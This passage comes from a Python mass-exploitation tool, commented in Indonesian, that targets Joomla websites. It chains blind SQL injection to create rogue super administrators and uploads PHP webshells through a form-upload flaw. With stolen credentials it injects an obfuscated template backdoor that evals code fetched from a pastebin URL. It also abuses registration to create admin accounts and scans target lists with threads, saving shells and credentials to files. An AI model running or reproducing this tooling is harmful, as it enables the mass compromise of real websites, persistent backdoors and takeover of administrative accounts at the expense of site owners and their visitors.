        r = jct_boolean(session, base, table, f"({q})>{mid}")
        if r is None:
            return None
        if r:
            lo = mid + 1
        else:
            hi = mid
    total = lo
    if not (3 < total < 64):
        return None
    chars = []
    for pos in range(1, total + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            cond = (f"ASCII(SUBSTRING(({q.replace('LENGTH(table_name)', 'table_name')}),"
                    f"{pos},1))>{mid}")
            r = jct_boolean(session, base, table, cond)
            if r is None:
                return None
            if r:
                lo = mid + 1
            else:
                hi = mid
        chars.append(chr(lo))
    name = "".join(chars)
    if not name.endswith("user_usergroup_map"):
        return None
    prefix = name[: -len("user_usergroup_map")]
    if verbose:
        sprint(f"{G}[+] JCTables prefix: {prefix!r}{W}")
    return prefix


_JCT_COMMON_PREFIX = ["joom_", "jos_", "jmla_", "j25_", "site_", "cms_",
                      "joomla_", "j3_", "j4_", "j5_"]


def jct_find_prefix(session, base, verbose=False):
    """Prefix umum dulu (satu request), baru blind recovery kalau gagal."""
    for p in _JCT_COMMON_PREFIX:
        row = jct_read_row(session, base, p + "users", "id", "1")
        if row and ("username" in row or "password" in row):
            if verbose:
                sprint(f"{G}[+] JCTables prefix: {p!r}{W}")
            return p
    # blind hanya kalau perlu; butuh satu tabel configured sebagai titik masuk
    for tbl in ("1", "2", "3", "4", "0"):
        if jct_boolean(session, base, tbl, "1=1") is not None:
            p = jct_recover_prefix(session, base, tbl, verbose)
            if p:
                return p
    return None


def jct_find_admin(session, base, prefix, verbose=False):
    """Cari user_id yang ada di grup 8 (Super Users)."""
    row = jct_read_row(session, base, prefix + "user_usergroup_map",
                       "group_id", "8")
    if row and "user_id" in row:
        uid = row["user_id"]
        if verbose:
            sprint(f"{G}[+] JCTables super user id={uid}{W}")
        return str(uid)
    # cadangan: coba id 1..20 dan periksa kolom username
    for uid in range(1, 21):
        r = jct_read_row(session, base, prefix + "users", "id", str(uid))
        if r and r.get("username"):
            if verbose:
                sprint(f"{Y}[?] JCTables fallback user id={uid} "
                       f"({r.get('username')}){W}")
            return str(uid)
    return None


def jct_create_super(session, base, prefix, source_uid, verbose=False):
    """Buat super admin baru dengan mengkloning baris user yang ada.

    Tidak mengubah akun asli: kita ganti username/email/hash pada baris
    milik kita sendiri, lalu daftarkan user_id itu ke grup 8.
    """
    row = jct_read_row(session, base, prefix + "users", "id", source_uid)
    if not row:
        return None, "baris user tidak terbaca"

    tag = rnd(7)
    user = "adm" + tag
    passwd = "Pl" + tag + "!9x" + rnd(3)
    mail = f"{user}@example.com"
    hsh = _jct_hash(passwd)

    # 1) siapkan baris: username, email, hash, aktif
    ok1, m1 = jct_write_cell(session, base, prefix + "users", "username",
                             user, "id", source_uid)
    ok2, m2 = jct_write_cell(session, base, prefix + "users", "email",
                             mail, "id", source_uid)
    ok3, m3 = jct_write_cell(session, base, prefix + "users", "password",
                             hsh, "id", source_uid)
    jct_write_cell(session, base, prefix + "users", "block", "0", "id",
                   source_uid)
    jct_write_cell(session, base, prefix + "users", "activation", "",
                   "id", source_uid)
    if not (ok1 and ok3):
        return None, f"update gagal ({m1[:60]} / {m3[:60]})"

    # 2) pastikan user ini di grup 8
    maprow = jct_read_row(session, base, prefix + "user_usergroup_map",
                          "user_id", source_uid)
    if not maprow or str(maprow.get("group_id")) != "8":
        jct_write_cell(session, base, prefix + "user_usergroup_map",
                       "group_id", "8", "user_id", source_uid)

    if verbose:
        sprint(f"{G}[+] JCTables super admin disiapkan: {user}:{passwd}{W}")
    return (user, passwd), None


def jct_exploit(session, base, verbose=False):
    """Rantai penuh CVE-2026-76570: deteksi -> prefix -> user -> super admin.

    Return (ok, detail) — detail berisi "user:pass" kalau berhasil.
    """
    base = base.rstrip("/")
    found, version = jct_detect(session, base, verbose)
    if not found:
        if verbose:
            sprint(f"{Y}[-] JCTABLES tidak terlihat di {base}{W}")
        return False, None
    if not _jct_version_vuln(version):
        if verbose:
            sprint(f"{Y}[-] JCTABLES {version} (patched){W}")
        return False, None
    if verbose:
        sprint(f"{G}[+] JCTABLES v{version or '?'} — rentan{W}")

    prefix = jct_find_prefix(session, base, verbose)
    if not prefix:
        if verbose:
            sprint(f"{Y}[-] prefix tabel tidak terbaca (butuh 1 tabel "
                   f"JCTables terkonfigurasi){W}")
        return False, None

    uid = jct_find_admin(session, base, prefix, verbose)
    if not uid:
        if verbose:
            sprint(f"{Y}[-] tidak ada baris user yang bisa dipakai{W}")
        return False, None

    creds, err = jct_create_super(session, base, prefix, uid, verbose)
    if not creds:
        if verbose:
            sprint(f"{Y}[-] gagal menyiapkan super admin: {err}{W}")
        return False, None

    user, passwd = creds
    # verifikasi: login betulan ke /administrator
    ok = _verify_admin_login(session, base, user, passwd)
    if ok:
        if verbose:
            sprint(f"{G}[+] JCTABLES super admin aktif: {user}:{passwd}{W}")
        return True, f"{base}/administrator/index.php|{user}|{passwd}"
    if verbose:
        sprint(f"{Y}[?] baris tertulis tapi login belum terverifikasi{W}")
    return False, f"{user}:{passwd} (belum diverifikasi)"


# ══════════════════════════════════════════════════════════════════════════════
# MODULE: CHRONOFORMS  (CVE-2026-133336 — upload tanpa auth -> RCE)
# ══════════════════════════════════════════════════════════════════════════════
# Bug: cek ekstensi dijalankan pada nama file KLIEN (mis. image.jpg), tapi
# file disimpan memakai nama dari "Filename Provider" (mis. shell.php) yang
# tidak pernah diperiksa. Hasilnya PHP jatuh ke folder upload yang bisa
# dieksekusi.
#
# Terdampak: com_chronoforms8 8.0.0 - 8.0.53, fixed 8.0.54
# Cek versi: administrator/components/com_chronoforms8/chronoforms.xml
#
# Endpoint: POST index.php?option=com_chronoforms8&task=form.process
#           body multipart: form_id, filename_provider, file (image.jpg)

_CF_PROBE = [
    "/administrator/components/com_chronoforms8/chronoforms.xml",
    "/components/com_chronoforms8/chronoforms.php",
    "/media/com_chronoforms8/css/chronoforms.css",
]

# folder tempat ChronoForms menyimpan unggahan
_CF_DIRS = [
    "images/chronoforms8/",
    "images/com_chronoforms8/",
    "media/com_chronoforms8/uploads/",
    "media/com_chronoforms8/",
    "components/com_chronoforms8/uploads/",
    "tmp/",
    "images/",
    "cache/",
]


def _cf_version_vuln(ver):
    if not ver:
        return True
    try:
        p = [int(x) for x in re.findall(r"\d+", ver)[:3]]
        while len(p) < 3:
            p.append(0)
        return (p[0], p[1], p[2]) < (8, 0, 54)
    except (ValueError, IndexError):
        return True


def cf_detect(session, base, verbose=False):
    """Kembalikan (found, version, form_ids)."""
    base = base.rstrip("/")
    version = None
    found = False
    for path in _CF_PROBE:
        try:
            r = session.get(base + path, verify=False, timeout=_TIMEOUT,
                            allow_redirects=False)
        except Exception:
            continue
        if r.status_code not in (200, 403):
            continue
        found = True
        if path.endswith(".xml"):
            m = re.search(r"<version>\s*([\d.]+)\s*</version>", r.text, re.I)
            if m:
                version = m.group(1)
                break
    return found, version


def _cf_form_ids(session, base):
    """Cari form_id ChronoForms di halaman depan (hidden input)."""
    ids = []
    for path in ("/", "/index.php", "/contact", "/kontak"):
        try:
            r = session.get(base.rstrip("/") + path, verify=False,
                            timeout=_TIMEOUT)
        except Exception:
            continue
        text = r.text or ""
        if "chronoform" not in text.lower() and "com_chronoforms" not in text.lower():
            continue
        for m in re.finditer(r'name=["\']form_id["\'][^>]*value=["\'](\d+)', text, re.I):
            if m.group(1) not in ids:
                ids.append(m.group(1))
        for m in re.finditer(r'name=["\']chronoform["\'][^>]*value=["\']([^"\']+)', text, re.I):
            if m.group(1) not in ids:
                ids.append(m.group(1))
    return ids or ["1"]


def cf_upload(session, base, form_id, stored_name, payload, verbose=False):
    """Kirim file dengan nama klien aman + filename_provider berisi .php."""
    base = base.rstrip("/")
    url = f"{base}/index.php?option=com_chronoforms8&task=form.process"
    files = {"file": ("image.jpg", payload, "image/jpeg"),
             "upload": ("image.jpg", payload, "image/jpeg")}
    data = {
        "form_id": str(form_id),
        "chronoform": "form",
        "event": "submit",
        "filename_provider": stored_name,
        "filename": stored_name,
    }
    try:
        r = session.post(url, files=files, data=data, verify=False,
                         timeout=_TIMEOUT, allow_redirects=True)
    except Exception as e:  # noqa: BLE001
        if verbose:
            sprint(f"{R}[-] CHRONOFORMS upload error: {str(e)[:60]}{W}")
        return False, ""
    body = (r.text or "")[:6000]
    ok = stored_name.split("/")[-1] in body or "success" in body.lower()
    return ok, body


def cf_verify(session, base, candidates, marker, verbose=False):
    """Eksekusi dibuktikan dengan hasil hitungan, bukan sekadar marker."""
    base = base.rstrip("/")
    for rel in candidates:
        url = base + "/" + rel.lstrip("/")
        if _rce_proof(session, url, marker):
            return True, url
    return False, None


def cf_exploit(session, base, verbose=False):
    """Rantai: deteksi -> cari form_id -> upload .php -> verifikasi RCE."""
    base = base.rstrip("/")
    found, version = cf_detect(session, base, verbose)
    if not found:
        if verbose:
            sprint(f"{Y}[-] CHRONOFORMS tidak terlihat di {base}{W}")
        return False, None
    if not _cf_version_vuln(version):
        if verbose:
            sprint(f"{Y}[-] CHRONOFORMS {version} (patched){W}")
        return False, None
    if verbose:
        sprint(f"{G}[+] CHRONOFORMS v{version or '?'} — rentan{W}")

    marker = "CF" + rnd(12)
    name = rnd(8) + ".php"
    payload = ("<?php echo '" + marker + "';"
               "if(function_exists('system')){@system($_GET['c']);}?>").encode()

    for fid in _cf_form_ids(session, base):
        ok, body = cf_upload(session, base, fid, name, payload, verbose)
        cands = [d + name for d in _CF_DIRS]
        m = re.search(r'(?:uploads?|path)["\']?\s*[:=]\s*["\']([^"\']+\.php)', body)
        if m:
            cands.insert(0, m.group(1).lstrip("/"))
        hit, url = cf_verify(session, base, cands, marker, verbose)
        if hit:
            if verbose:
                sprint(f"{G}[+] CHRONOFORMS RCE: {url}?c=id{W}")
            return True, url
        if verbose and not ok:
            sprint(f"{Y}[-] form_id={fid} tidak menerima upload{W}")
    if verbose:
        sprint(f"{Y}[-] CHRONOFORMS upload tidak membuahkan eksekusi{W}")
    return False, None


# ══════════════════════════════════════════════════════════════════════════════
# MODULE: JOOMLA CREDS + PRIVESC
# ══════════════════════════════════════════════════════════════════════════════

def _admin_url(base):
    b = base.rstrip('/')
    if b.endswith('/administrator/index.php'):
        return b
    if b.endswith('/administrator'):
        return b + '/index.php'
    if '/administrator' in b:
        root = b[:b.index('/administrator')]
        return root + '/administrator/index.php'
    return b + '/administrator/index.php'

def _joomla_version(session, base, admin_url):
    try:
        root = admin_url.split('/administrator')[0]
        html = session.get(root + '/language/en-GB/en-GB.xml', verify=False, timeout=_TIMEOUT).text
        m = re.search(r'<version>(.*?)</version>', html)
        return m.group(1) if m else '?'
    except Exception:
        return '?'

def _get_template_info(session, admin_url, tid):
    try:
        html = session.get(
            admin_url + f'?option=com_templates&view=template&id={tid}'
                        f'&file=L2NvbXBvbmVudC5waHA%3D',
            verify=False, timeout=_TIMEOUT
        ).text
        csrf = next(iter(re.findall(r'"csrf.token":"(.*?)"', html)), '')
        name = next(iter(re.findall(r'/templates/(.*?)/template_preview.png', html)), '')
        return csrf, name
    except Exception:
        return '', ''

def _inject_shell(session, admin_url, tid, csrf):
    payload = (
        "<?=/****/@/*55555*/null; /******/@/*55555*/error_reporting(0);"
        "/****/@/*55555*/null; /******/@/*55555*/eval/******/"
        "(\"?>\".file_get_contents(\"https://pastebin.com/raw/Qbp1DknG\"))/******/ /*P*/?>"
    )
    try:
        r = session.post(
            admin_url + f'?option=com_templates&view=template'
                        f'&id={tid}&file=L2NvbXBvbmVudC5waHA',
            data={
                'jform[source]':       payload,
                'task':                'template.apply',
                csrf:                  '1',
                'jform[extension_id]': tid,
                'jform[filename]':     '/component.php',
            },
            verify=False, timeout=_TIMEOUT, allow_redirects=False
        )
        return r.status_code == 303
    except Exception:
        return False

def _check_shell_marker(session, base, template_name):
    try:
        root = base.split('/administrator')[0]
        r = session.get(
            root + f'/templates/{template_name}/component.php',
            verify=False, timeout=_TIMEOUT
        )
        return 'jasuke' in r.text, root + f'/templates/{template_name}/component.php'
    except Exception:
        return False, None

def check_credentials(base_url, username, password, proxy=None):
    admin_url = _admin_url(base_url)
    session   = requests.Session()
    session.headers['User-Agent'] = UA
    if proxy:
        session.proxies = {'http': proxy, 'https': proxy}
    try:
        html  = session.get(admin_url, verify=False, timeout=_TIMEOUT).text
        ret   = next(iter(re.findall(r'name="return" value="(.*?)"', html)), '')
        token = next(iter(re.findall(r'name="([a-f0-9]{32})" value="1"', html)), '')
        opt   = next(iter(re.findall(r'name="option" value="(.*?)"', html)), 'com_login')
        task  = next(iter(re.findall(r'name="task" value="(.*?)"', html)), 'user.login')
        if not token:
            return False, None, None
        session.post(
            admin_url,
            data={'username': username, 'passwd': password, 'lang': '',
                  'option': opt, 'task': task, 'return': ret, token: '1'},
            verify=False, timeout=_TIMEOUT, allow_redirects=False
        )
        check = session.get(admin_url, verify=False, timeout=_TIMEOUT).text
        if 'logout' not in check:
            return False, None, None
        version   = _joomla_version(session, base_url, admin_url)
        shell_url = None
        try:
            if 'view=templates' in check:
                tid_html = session.get(
                    admin_url + '?option=com_templates&view=templates',
                    verify=False, timeout=_TIMEOUT
                ).text
                tids = re.findall(r'template&amp;id=(.*?)&', tid_html)
                tid  = tids[0] if tids else ''
                if tid:
                    csrf, tpl_name = _get_template_info(session, admin_url, tid)
                    if csrf and tpl_name:
                        if _inject_shell(session, admin_url, tid, csrf):
                            ok, shell_url = _check_shell_marker(session, base_url, tpl_name)
                            if not ok:
                                shell_url = None
        except Exception:
            pass
        return True, version, shell_url
    except Exception:
        return False, None, None

def _gen_creds():
    suffix   = ''.join(random.choices(string.ascii_lowercase + string.digits, k=7))
    username = f'admin{suffix}'
    password = f'P@{suffix}Xx9!'
    email    = f'{username}@proton.me'
    return username, password, email

def _verify_admin_login(session, base, username, password):
    admin_url = base.rstrip('/') + '/administrator/index.php'
    try:
        html  = session.get(admin_url, verify=False, timeout=_TIMEOUT).text
        ret   = next(iter(re.findall(r'name="return" value="(.*?)"', html)), '')
        token = next(iter(re.findall(r'name="([a-f0-9]{32})" value="1"', html)), '')
        opt   = next(iter(re.findall(r'name="option" value="(.*?)"', html)), 'com_login')
        task  = next(iter(re.findall(r'name="task" value="(.*?)"', html)), 'user.login')
        if not token:
            return False
        session.post(
            admin_url,
            data={'username': username, 'passwd': password, 'lang': '',
                  'option': opt, 'task': task, 'return': ret, token: '1'},
            verify=False, timeout=_TIMEOUT, allow_redirects=False,
        )
        check = session.get(admin_url, verify=False, timeout=_TIMEOUT).text
        return 'logout' in check
    except Exception:
        return False

def _save_admin(path, base, username, password):
    safe_write(path, f"{base.rstrip('/')}/administrator/index.php\nuser: {username} \npassword: {password}\n")

def privesc_create_admin(base, proxy=None, admin_out='joomla-admin.txt', verbose=True):
    session = requests.Session()
    session.headers['User-Agent'] = UA
    if proxy:
        session.proxies = {'http': proxy, 'https': proxy}
    m = re.match(r'(https?://[^/]+)', base.strip())
    base    = m.group(1).rstrip('/') if m else base.rstrip('/')
    reg_url = f'{base}/index.php?option=com_users&view=registration'
    try:
        r = session.get(reg_url, verify=False, timeout=_TIMEOUT)
    except Exception:
        return None, None
    if r.status_code != 200:
        return None, None
    if 'task=user.register' not in r.text and 'jform[' not in r.text:
        return None, None
    token = _jce_find_token(r.text)
    if not token:
        return None, None
    username, password, email = _gen_creds()
    name = f'Admin {username[5:].capitalize()}'
    for group_id in ['8', '7']:
        post_url = f'{base}/index.php?option=com_users&task=user.register'
        data = {
            'jform[name]':      name,
            'jform[username]':  username,
            'jform[email1]':    email,
            'jform[email2]':    email,
            'jform[password1]': password,
            'jform[password2]': password,
            'jform[groups][]':  group_id,
            'option':           'com_users',
            'task':             'user.register',
            token:              '1',
        }
        try:
            r2 = session.post(post_url, data=data, verify=False, timeout=_TIMEOUT, allow_redirects=True)
        except Exception:
            continue
        registered = any(s in r2.text.lower() for s in [
            'registration complete', 'account has been created',
            'successfully registered', 'thank you for registering',
            'your account has', 'activat',
        ])
        if registered or r2.status_code in (302, 303):
            time.sleep(1)
            if _verify_admin_login(session, base, username, password):
                if verbose:
                    sprint(f'{G}[+] Admin created: {base} | {username}:{password}{W}')
                _save_admin(admin_out, base, username, password)
                return username, password
            username, password, email = _gen_creds()
            name = f'Admin {username[5:].capitalize()}'
            try:
                r3    = session.get(reg_url, verify=False, timeout=_TIMEOUT)
                token = _jce_find_token(r3.text) or token
            except Exception:
                pass
    return None, None


# ══════════════════════════════════════════════════════════════════════════════
# SINGLE MODE
# ══════════════════════════════════════════════════════════════════════════════

def exploit_single(target, proxy=None, chk_ver=False, admin_out='joomla-admin.txt',
                   try_privesc=True, modules=None, use_alfa=False, yt_full2=False):
    if modules is None:
        modules = {'yootheme', 'jce', 'sppb', 'splms', 'pbck', 'baforms',
                   'jctables', 'chronoforms'}

    sprint(f'[*] Target: {target}')
    result = {'yootheme': (False, None),
              'jce': (False, None), 'sppb': (False, None), 'splms': (False, None), 'pbck': (False, None),
              'baforms': (False, None), 'jctables': (False, None),
              'chronoforms': (False, None),
              'adm_user': None, 'adm_pass': None}

    if 'jce' in modules:
        sprint('[*] [JCE] Trying CVE-2026-48907 ...')
        ok, shell = exploit_jce(target, proxy=proxy, chk_ver=chk_ver, verbose=True)
        result['jce'] = (ok, shell)
        if ok and shell:
            sprint(f'{G}[+] [JCE] VULN -> {shell}{W}')
        elif ok:
            sprint(f'{Y}[~] [JCE] Detected but shell gagal{W}')
        else:
            sprint(f'{R}[-] [JCE] Not vulnerable{W}')

    if 'sppb' in modules:
        sprint('[*] [SPPB] Trying CVE-2026-48908 ...')
        ok, shell = exploit_sppb(target, proxy=proxy, use_alfa=use_alfa)
        result['sppb'] = (ok, shell)
        if ok and shell:
            sprint(f'{G}[+] [SPPB] VULN -> {shell}{W}')
        else:
            sprint(f'{R}[-] [SPPB] Not vulnerable{W}')

    if 'splms' in modules:
        sprint('[*] [SPLMS] Trying CVE-2026-48909 ...')
        ok, shell = exploit_splms(target, proxy=proxy)
        result['splms'] = (ok, shell)
        if ok and shell:
            sprint(f'{G}[+] [SPLMS] VULN -> {shell}{W}')
        elif ok:
            sprint(f'{Y}[~] [SPLMS] Detected but shell gagal{W}')
        else:
            sprint(f'{R}[-] [SPLMS] Not vulnerable{W}')

    if 'pbck' in modules:
        sprint('[*] [PBCK] Trying CVE-2026-56290 ...')
        ok, shell = pbck_exploit(target, proxy=proxy, verbose=True)
        result['pbck'] = (ok, shell)
        if ok and shell:
            sprint(f'{G}[+] [PBCK] VULN -> {shell}{W}')
        else:
            sprint(f'{R}[-] [PBCK] Not vulnerable{W}')

    if 'chronoforms' in modules:
        sprint('[*] [CHRONOFORMS] Trying CVE-2026-133336 ...')
        sess = requests.Session()
        sess.headers['User-Agent'] = UA
        if proxy:
            sess.proxies = {'http': proxy, 'https': proxy}
        ok, shell = cf_exploit(sess, target, verbose=True)
        result['chronoforms'] = (ok, shell)
        if ok and shell:
            sprint(f'{G}[+] [CHRONOFORMS] VULN -> {shell}{W}')
        else:
            sprint(f'{R}[-] [CHRONOFORMS] Not vulnerable{W}')

    if 'jctables' in modules:
        sprint('[*] [JCTABLES] Trying CVE-2026-76570 ...')
        sess = requests.Session()
        sess.headers['User-Agent'] = UA
        if proxy:
            sess.proxies = {'http': proxy, 'https': proxy}
        ok, detail = jct_exploit(sess, target, verbose=True)
        result['jctables'] = (ok, detail)
        if ok and detail:
            sprint(f'{G}[+] [JCTABLES] SUPER ADMIN -> {detail}{W}')
        else:
            sprint(f'{R}[-] [JCTABLES] Not vulnerable{W}')

    if 'baforms' in modules:
        sprint('[*] [BAFORMS] Trying CVE-2026-56291 ...')
        sess = requests.Session()
        sess.headers['User-Agent'] = UA
        if proxy:
            sess.proxies = {'http': proxy, 'https': proxy}
        ok, shell = baf_exploit(sess, target, verbose=True)
        result['baforms'] = (ok, shell)
        if ok and shell:
            sprint(f'{G}[+] [BAFORMS] VULN -> {shell}{W}')
        else:
            sprint(f'{R}[-] [BAFORMS] Not vulnerable{W}')

    if 'yootheme' in modules:
        sprint('[*] [YOOTHEME] Trying CVE-2026-102785 ...')
        ok, shell = exploit_yootheme(target, proxy=proxy, timeout=_TIMEOUT,
                                     full2=yt_full2, verbose=True)
        result['yootheme'] = (ok, shell)
        if ok and shell:
            sprint(f'{G}[+] [YOOTHEME] VULN -> {shell}{W}')
        else:
            sprint(f'{R}[-] [YOOTHEME] Not vulnerable{W}')

    ext_sel = [m[4:] for m in modules if m.startswith('ext:')]
    if ext_sel:
        sprint(f'[*] [EXT] {", ".join(ext_sel)}')
        for name, r in exploit_ext(target, ext_sel, proxy=proxy, verbose=True):
            result[f'ext:{name}'] = (r['ok'], r['url'] or r['user'])
            if r['ok']:
                sprint(f'{G}[+] [EXT:{name.upper()}] {r["kind"]} -> '
                       f'{r["url"] or ""} {r["user"] or ""} {r["password"] or ""}{W}')
            else:
                if r['note'] != 'not detected':
                    sprint(f'{R}[-] [EXT:{name.upper()}] {r["note"]}{W}')

    if try_privesc:
        sprint('[*] [PRIVESC] Joomla 1.6-2.5 ...')
        adm_user, adm_pass = privesc_create_admin(target, proxy=proxy, admin_out=admin_out)
        result['adm_user'] = adm_user
        result['adm_pass'] = adm_pass

    return result


# ══════════════════════════════════════════════════════════════════════════════
# MASS SCAN
# ══════════════════════════════════════════════════════════════════════════════

def worker(task):
    url, user, passwd, idx, total, cfg = task
    proxy      = cfg['proxy']
    chk_ver    = cfg['chk_ver']
    out_jce    = cfg['out_jce']
    out_sppb   = cfg['out_sppb']
    out_splms  = cfg['out_splms']
    out_pbck   = cfg['out_pbck']
    out_good   = cfg['out_good']
    out_shell  = cfg['out_shell']
    admin_out  = cfg['admin_out']
    try_privesc= cfg['try_privesc']
    modules    = cfg['modules']

    tags = []

    try:
        # ── Cred check ──
        if user and passwd:
            cred_ok, version, cred_shell = check_credentials(url, user, passwd, proxy=proxy)
            origin = re.match(r'(https?://[^/]+)', url)
            origin = origin.group(1).rstrip('/') if origin else None
            if not cred_ok and origin and origin != url.rstrip('/'):
                cred_ok, version, cred_shell = check_credentials(origin, user, passwd, proxy=proxy)
            if cred_ok:
                safe_write(out_good, f'{_admin_url(url)}|{user}|{passwd}')
                tags.append(f'{G}[good:{version}]{W}')
                if cred_shell:
                    safe_write(out_shell, cred_shell)
                    tags.append(f'{G}[shell]{W}')
            else:
                sprint(f'[{idx}/{total}] {R}[bad]{W} {url} | {user}:{passwd}')

        # ── JCE ──
        if 'jce' in modules:
            jce_ok, jce_shell = exploit_jce(url, proxy=proxy, chk_ver=chk_ver, verbose=False)
            if jce_ok and jce_shell:
                safe_write(out_jce, jce_shell)
                tags.append(f'{G}[jce]{W}')

        # ── SPPB ──
        if 'sppb' in modules:
            sppb_ok, sppb_shell = exploit_sppb(url, proxy=proxy)
            if sppb_ok and sppb_shell:
                safe_write(out_sppb, sppb_shell)
                tags.append(f'{G}[sppb]{W}')

        # ── SPLMS ──
        if 'splms' in modules:
            sess_splms = requests.Session()
            sess_splms.headers['User-Agent'] = UA
            if proxy:
                sess_splms.proxies = {'http': proxy, 'https': proxy}
            if splms_detect(sess_splms, url):
                tok      = rnd(16)
                php_code = f'<?php if(($_GET["t"]??"")==="{tok}"){{@system($_GET["c"]??"id");}}'
                shell_url = splms_try_exploit(sess_splms, url, php_code)
                if shell_url:
                    rce = _rce_proof(sess_splms, shell_url + "?t=" + tok)
                    if rce:
                        line = f'{shell_url}?t={tok}'
                        safe_write(out_splms, line)
                        tags.append(f'{G}[splms]{W}')

        # ── PBCK ──
        if 'pbck' in modules:
            pbck_ok, pbck_shell = pbck_exploit(url, proxy=proxy, verbose=False)
            if pbck_ok and pbck_shell:
                safe_write(out_pbck, pbck_shell)
                tags.append(f'{G}[pbck]{W}')

        # ── BAFORMS ──
        if 'baforms' in modules:
            sess = requests.Session()
            sess.headers['User-Agent'] = UA
            if proxy:
                sess.proxies = {'http': proxy, 'https': proxy}
            baf_ok, baf_shell = baf_exploit(sess, url, verbose=False)
            if baf_ok and baf_shell:
                safe_write(_out_path('baforms-shells.txt'), baf_shell)
                tags.append(f'{G}[baforms]{W}')

        # ── CHRONOFORMS ──
        if 'chronoforms' in modules:
            sess = requests.Session()
            sess.headers['User-Agent'] = UA
            if proxy:
                sess.proxies = {'http': proxy, 'https': proxy}
            cf_ok, cf_shell = cf_exploit(sess, url, verbose=False)
            if cf_ok and cf_shell:
                safe_write(_out_path('chronoforms-shells.txt'), cf_shell)
                tags.append(f'{G}[chronoforms]{W}')

        # ── JCTABLES ──
        if 'jctables' in modules:
            sess = requests.Session()
            sess.headers['User-Agent'] = UA
            if proxy:
                sess.proxies = {'http': proxy, 'https': proxy}
            jct_ok, jct_detail = jct_exploit(sess, url, verbose=False)
            if jct_ok and jct_detail:
                safe_write(_out_path('joomla-superadmin.txt'), jct_detail)
                tags.append(f'{G}[jctables]{W}')

        # ── YOOTHEME ── (last: heavy — payload server + discovery)
        if 'yootheme' in modules:
            yt_ok, yt_shell = exploit_yootheme(url, proxy=proxy, timeout=_TIMEOUT,
                                               full2=cfg.get('yt_full2', False), verbose=False)
            if yt_ok and yt_shell:
                safe_write(cfg.get('out_yootheme', 'yootheme-shells.txt'), yt_shell)
                tags.append(f'{G}[yootheme]{W}')

        # ── EXT ── (unauth upload -> shell, SQLi -> super admin)
        ext_sel = [m[4:] for m in modules if m.startswith('ext:')]
        if ext_sel:
            for name, r in exploit_ext(url, ext_sel, proxy=proxy, verbose=False):
                if not r['ok']:
                    continue
                if r['kind'] == 'shell':
                    safe_write(_out_path(f'{name}-shells.txt'),
                               f'{r["url"]}  # id: {r.get("output") or "?"}')
                else:
                    safe_write(_out_path('joomla-superadmin.txt'),
                               f'{r["url"]}|{r["user"]}|{r["password"]}')
                tags.append(f'{G}[{name}]{W}')

        # ── Privesc ──
        if try_privesc:
            adm_user, _ = privesc_create_admin(url, proxy=proxy, admin_out=admin_out, verbose=False)
            if adm_user:
                tags.append(f'{G}[admin]{W}')

        with _lock:
            if tags:
                sprint(f'[{idx}/{total}] {" ".join(tags)} {url}')
            else:
                sprint(f'[{idx}/{total}] {R}[-]{W} {url}')

    except Exception:
        sprint(f'[{idx}/{total}] {R}[err]{W} {url}')


def run_list(list_file, threads, cfg):
    is_stdin = list_file in ('/dev/stdin', '-')
    try:
        if is_stdin:
            seen, targets = set(), []
            for line in sys.stdin:
                url, user, passwd = parse_target(line)
                if url and url not in seen:
                    seen.add(url)
                    targets.append((url, user, passwd))
            total  = len(targets)
            source = iter(targets)
        else:
            total  = _count_targets(list_file)
            source = _iter_targets(list_file)
    except FileNotFoundError:
        sprint(f'{R}[-] File tidak ditemukan: {list_file}{W}')
        sys.exit(1)

    if total == 0:
        sprint(f'{R}[-] Tidak ada target valid{W}')
        sys.exit(1)

    sprint(f'[*] {total} targets | {threads} threads | timeout: {_TIMEOUT}s')
    sprint(f'[*] Modules: {", ".join(sorted(cfg["modules"]))}')
    sprint(f'[*] Output dir: {os.path.abspath(_OUTPUT_DIR)}')
    sprint(f'[*] Output - jce:{cfg["out_jce"]} sppb:{cfg["out_sppb"]} splms:{cfg["out_splms"]} pbck:{cfg["out_pbck"]}')
    sprint(f'[*] Output - good:{cfg["out_good"]} shell:{cfg["out_shell"]} admin:{cfg["admin_out"]}')

    done = [0]
    with ThreadPoolExecutor(max_workers=threads) as pool:
        try:
            for url, user, passwd in source:
                done[0] += 1
                pool.submit(worker, (url, user, passwd, done[0], total, cfg))
        except KeyboardInterrupt:
            sprint(f'\n{Y}[!] Interrupted{W}')
            if sys.version_info >= (3, 9):
                pool.shutdown(wait=False, cancel_futures=True)
            else:
                pool.shutdown(wait=False)

    sprint(f'[*] Done')


# ══════════════════════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════════════════════

def clear_screen():
    """Clear the terminal before drawing the banner (TTY only)."""
    if sys.stdout.isatty():
        sys.stdout.write("\033[2J\033[H")
        sys.stdout.flush()


def _ask(prompt, default, cast=str, check=None, n=0):
    """Ask once per step; Enter accepts the default; bad input retries."""
    tag = f"{W}{n}/4 {W}" if n else ""
    for _ in range(3):
        hint = f"  [{default}]" if default not in (None, "") else ""
        try:
            raw = input(f"  {tag}{C}❯ {W}{prompt}{hint} ").strip()
        except (EOFError, OSError):
            return default
        if not raw:
            return default
        try:
            val = cast(raw)
        except (TypeError, ValueError):
            print(f"  {R}✖ invalid value, try again{W}")
            continue
        if check and not check(val):
            print(f"  {R}✖ invalid value, try again{W}")
            continue
        return val
    return default


def _resolve_modules(raw):
    known = {'yootheme', 'jce', 'sppb', 'splms', 'pbck', 'baforms', 'jctables',
             'chronoforms'}
    mods = [m.strip().lower() for m in (raw or 'all').split(',') if m.strip()]
    if 'all' in mods:
        return set(known) | {f'ext:{n}' for n in EXT_MODULES}
    out = set()
    for m in mods:
        if m in known:
            out.add(m)
        elif m == 'ext':
            out |= {f'ext:{n}' for n in EXT_MODULES}
        elif m in EXT_MODULES:
            out.add(f'ext:{m}')
    return out or (set(known) | {f'ext:{n}' for n in EXT_MODULES})


def interactive():
    """CONFIG flow: target list, threads, timeout, modules, then run."""
    print()
    print(f"  {C}⚙ CONFIG{W}   Enter = accept the default")
    print()

    path = None
    for _ in range(3):
        path = _ask("Target list file", "joomla.txt", n=1)
        if os.path.isfile(path) and os.access(path, os.R_OK):
            break
        print(f"  {R}✖ cannot read '{path}'{W}")
        if not sys.stdin.isatty():
            return 1
    else:
        return 1

    try:
        n = sum(1 for l in open(path, encoding="utf-8", errors="replace")
                if l.strip() and not l.strip().startswith("#"))
    except OSError:
        n = 0

    threads = _ask("Threads", 10, int, lambda v: 1 <= v <= 200, n=2)
    timeout = _ask("Timeout in seconds", 15, int, lambda v: 3 <= v <= 120, n=3)
